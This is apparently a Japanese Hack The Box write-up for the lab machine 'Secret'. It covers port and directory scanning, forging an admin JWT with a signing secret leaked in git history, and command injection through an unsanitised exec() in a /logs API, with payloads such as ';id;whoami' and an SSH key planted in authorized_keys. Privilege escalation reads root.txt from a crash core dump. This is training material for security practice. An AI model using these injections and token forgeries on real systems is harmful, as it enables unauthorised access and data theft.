# Machine - Secret

- EASY
- Linux

curlを使って、WebAPIを叩きながら、サーバへの足掛かりを探す問題。

権限昇格するために、プログラムにファイルを読み込ませ、
意図的にSIGSEGVシグナルでcoreを吐かせて、
stringsコマンドでフラグをゲットする手法だった。

## port scan

#ポート80 は #httpd 
#ポート22 
#ポート3000 #Node.js
```text
lqq(kali?kali)-[~/htb/secret]
mq$ nmap -sV -sC -Pn  secret.htb
Host discovery disabled (-Pn). All addresses will be marked 'up' and scan times will be slower.
Starting Nmap 7.91 ( https://nmap.org ) at 2022-01-23 00:13 EST
Nmap scan report for secret.htb (10.10.11.120)
Host is up (0.17s latency).
Not shown: 997 closed ports
PORT     STATE SERVICE VERSION
22/tcp   open  ssh     OpenSSH 8.2p1 Ubuntu 4ubuntu0.3 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey:
|   3072 97:af:61:44:10:89:b9:53:f0:80:3f:d7:19:b1:e2:9c (RSA)
|   256 95:ed:65:8d:cd:08:2b:55:dd:17:51:31:1e:3e:18:12 (ECDSA)
|_  256 33:7b:c1:71:d3:33:0f:92:4e:83:5a:1f:52:02:93:5e (ED25519)
80/tcp   open  http    nginx 1.18.0 (Ubuntu)
|_http-server-header: nginx/1.18.0 (Ubuntu)
|_http-title: DUMB Docs
3000/tcp open  http    Node.js (Express middleware)
|_http-title: DUMB Docs
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 42.66 seconds
```

## Enumulation


```text
lqq(kali?kali)-[~/htb/secret]
mq$ gobuster dir -u http://secret.htb -w /usr/share/wordlists/dirbuster/directory-list-2.3-small.txt
===============================================================
Gobuster v3.1.0
by OJ Reeves (@TheColonial) & Christian Mehlmauer (@firefart)
===============================================================
[+] Url:                     http://secret.htb
[+] Method:                  GET
[+] Threads:                 10
[+] Wordlist:                /usr/share/wordlists/dirbuster/directory-list-2.3-small.txt
[+] Negative Status codes:   404
[+] User Agent:              gobuster/3.1.0
[+] Timeout:                 10s
===============================================================
2022/01/23 00:14:34 Starting gobuster in directory enumeration mode
===============================================================
/download             (Status: 301) [Size: 183] [--> /download/]
/docs                 (Status: 200) [Size: 20720]
/assets               (Status: 301) [Size: 179] [--> /assets/]
/api                  (Status: 200) [Size: 93]
/Docs                 (Status: 200) [Size: 20720]



```

## Access

WEBサイトは、APIのドキュメントページのようだ。

サンプルのソースコードをダウンロードできる。

ドキュメントを見て、アカウントの登録APIを試してみると、作れた。

```text
curl  -X POST -H 'Content-Type: application/json'  http://secret.htb:3000/api/user/register  -d '{"name": "yamada","email": "yamada@dasith.works","password": "yamada"}'
```

ログインするとJWT(Json Web Token)も得られた。
```text
lqq(kali? kali)-[~/htb/secret]
mq$ curl  -X POST -H 'Content-Type: application/json'  http://secret.htb:3000/api/user/login  -d '{"email": "yamada@dasith.works","password": "yamada"}'
eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJfaWQiOiI2MWVjZjU2NWMzNGJhYjA0NWU4MWE2YjYiLCJuYW1lIjoieWFtYWRhIiwiZW1haWwiOiJ5YW1hZGFAZGFzaXRoLndvcmtzIiwiaWF0IjoxNjQyOTE5NDI1fQ.GQiYkInO-uKkX6Zgap4t9DuoBxu1DJzuG9KRyN67dBc
```

normalユーザーの情報があられた。
```text
lqq(kali? kali)-[~/htb/secret]
mq$ curl  -X GET -H 'Content-Type: application/json' -H 'auth-token: eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJfaWQiOiI2MWVjZjU2NWMzNGJhYjA0NWU4MWE2YjYiLCJuYW1lIjoieWFtYWRhIiwiZW1haWwiOiJ5YW1hZGFAZGFzaXRoLndvcmtzIiwiaWF0IjoxNjQyOTE5NDI1fQ.GQiYkInO-uKkX6Zgap4t9DuoBxu1DJzuG9KRyN67dBc'  http://secret.htb:3000/api/priv
{"role":{"role":"you are normal user","desc":"yamada"}}
```


### adminでログイン

```local-web/routes/private.js```にて、
theadminという名前のユーザーを管理者と認識する実装となっていることが分かった。

theadminはすでに登録済み、ただしパスワードはわからないという状況だが、
JWTのログイン名だけを変更するだけでログインできるのでは？

[JWTのデバッグサイト](https://jwt.io/)に、先ほど作ったアカウントのJWTを入力してみる。

![[assets/Pasted image 20220123163917.png]]

このJWTでイケるかと思いきやNGとなった。

```text
$ curl  -X GET -H 'Content-Type: application/json' -H 'auth-token: eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJfaWQiOiI2MWVjZjU2NWMzNGJhYjA0NWU4MWE2YjYiLCJuYW1lIjoidGhlYWRtaW4iLCJlbWFpbCI6InlhbWFkYUBkYXNpdGgud29ya3MiLCJpYXQiOjE2NDI5MTk0MjV9.9bSXRjdaB54DYpjA1T87ts7vCqwiDi41PycuG1-BFDY'  http://secret.htb:3000/api/priv
Invalid Token
```

.envファイルに```TOKEN_SECRET=secret```とある。
Gitのlogを見てみると、怪しいログがある。
```text
commit 67d8da7a0e53d8fadeb6b36396d86cdcd4f6ec78
Author: dasithsv <dasithsv@gmail.com>
Date:   Fri Sep 3 11:30:17 2021 +0530

    removed .env for security reasons
```

diffを見てみると、Tokenが記載されていた。
```text
-TOKEN_SECRET = gXr67TtoQL8TShUc8XYsK2HvsBYfyQSFCFZe4MQp7gRpFuMkKjcM72CNQN4fMfbZEKx4i7YiWuNAkmuTcdEriCMm9vPAYkhpwPTiuVwVhvwE
+TOKEN_SECRET = secret
```

上記Tokenを含めたJWTを作る。

![[assets/Pasted image 20220123164336.png]]

作ったJWTで試してみると、認証を通すことができた。
```text
$ curl  -X GET -H 'Content-Type: application/json' \
-H 'auth-token: eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJfaWQiOiI2MWVjZjU2NWMzNGJhYjA0NWU4MWE2YjYiLCJuYW1lIjoidGhlYWRtaW4iLCJlbWFpbCI6InlhbWFkYUBkYXNpdGgud29ya3MiLCJpYXQiOjE2NDI5MTk0MjV9.GkxnF5HsyfiSXvL_XoqQ0_fg5AAB7EuzGuFPKrkQ6n0' \
http://secret.htb:3000/api/priv

{"creds":{"role":"admin","username":"theadmin","desc":"welcome back admin"}}                                         
```

### shell実行

```/log```というAPIがあり、file名を最終的にexec()に渡している。
サニタイズしてないので、セミコロンで適当に連結していけばよさそう。

```javascript
//private.js
router.get('/logs', verifytoken, (req, res) => {
    const file = req.query.file;
    const userinfo = { name: req.user }
    const name = userinfo.name.name;

    if (name == 'theadmin'){
        const getLogs = `git log --oneline ${file}`;
        exec(getLogs, (err , output) =>{
            if(err){
                res.status(500).send(err);
                return
            }
            res.json(output);
        })
    }
    else{
        res.json({
            role: {
                role: "you are normal user",
                desc: userinfo.name.name
            }
        })
    }
})
```

想定通り、Shellが取れた。

```text
lqq(kali? kali)-[~/htb/secret/local-web/routes]
mq$  curl  -X GET -H 'Content-Type: application/json' \
-H 'auth-token: eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJfaWQiOiI2MWVjZjU2NWMzNGJhYjA0NWU4MWE2YjYiLCJuYW1lIjoidGhlYWRtaW4iLCJlbWFpbCI6InlhbWFkYUBkYXNpdGgud29ya3MiLCJpYXQiOjE2NDI5MTk0MjV9.GkxnF5HsyfiSXvL_XoqQ0_fg5AAB7EuzGuFPKrkQ6n0' \
'http://secret.htb:3000/api/logs?file=hoge.txt;id;whoami' | sed 's/\\n/\n/g'
  % Total    % Received % Xferd  Average Speed   Time    Time     Time  Current
                                 Dload  Upload   Total   Spent    Left  Speed
100    65  100    65    0     0    161      0 --:--:-- --:--:-- --:--:--   161
"uid=1000(dasith) gid=1000(dasith) groups=1000(dasith)
dasith
"                                                    
```

ユーザーのフラグゲット。

```text
$  curl  -X GET -H 'Content-Type: application/json' \
-H 'auth-token: eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJfaWQiOiI2MWVjZjU2NWMzNGJhYjA0NWU4MWE2YjYiLCJuYW1lIjoidGhlYWRtaW4iLCJlbWFpbCI6InlhbWFkYUBkYXNpdGgud29ya3MiLCJpYXQiOjE2NDI5MTk0MjV9.GkxnF5HsyfiSXvL_XoqQ0_fg5AAB7EuzGuFPKrkQ6n0' \
'http://secret.htb:3000/api/logs?file=hoge.txt;cat+/home/dasith/user.txt' | sed 's/\\n/\n/g'
  % Total    % Received % Xferd  Average Speed   Time    Time     Time  Current
                                 Dload  Upload   Total   Spent    Left  Speed
100    36  100    36    0     0     97      0 --:--:-- --:--:-- --:--:--    97
"f6439a54bccd36fbe00313ef2f4ece74
"                                                                                                                    
```

### SSHを張る

kaliでSSH公開鍵・秘密鍵を作って、
サーバに公開鍵を持って行って繋げる

なお、公開鍵はURLエンコードして、echoする必要がある。
```
// kali
$ ssh-keygen -t rsa -b 4096 -f secret.htb -P ''

$  curl  -X GET -H 'Content-Type: application/json' \
-H 'auth-token: eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJfaWQiOiI2MWVjZjU2NWMzNGJhYjA0NWU4MWE2YjYiLCJuYW1lIjoidGhlYWRtaW4iLCJlbWFpbCI6InlhbWFkYUBkYXNpdGgud29ya3MiLCJpYXQiOjE2NDI5MTk0MjV9.GkxnF5HsyfiSXvL_XoqQ0_fg5AAB7EuzGuFPKrkQ6n0' \
'http://secret.htb:3000/api/logs?file=hoge.txt;mkdir+/home/dasith/.ssh;echo+URLエンコードした公開鍵+>>+/home/dasith/.ssh/authorized_keys' | sed 's/\\n/\n/g'

$ ssh -i secret.htb -l dasith secret.htb
```

## 管理者権限を取得

/optにcountプログラムがある。
このプログラムは、ファイルパスを与えると、単語数と行数を出力する。

このプログラムに/root/root.txtを読み込ませて、coreを吐かせる。

```text
dasith@secret:/opt$ ./count
Enter source file/directory name: /root/root.txt

Total characters = 33
Total words      = 2
Total lines      = 2
Save results a file? [y/N]: Segmentation fault (core dumped)
```

```/var/crash/_opt_count.1000.crash```にcoreが生成された。

```text
$ apport-unpack /var/crash/_opt_count.1000.crash  /tmp/core
$ cd /tmp/core
$ ls
Architecture  Date           ExecutablePath       _LogindSession  ProcCmdline  ProcEnviron  ProcStatus  Uname
CoreDump      DistroRelease  ExecutableTimestamp  ProblemType     ProcCwd      ProcMaps     Signal      UserGroups
$ strings CoreDump
c7809a1ce527696960d1c035ea212233
```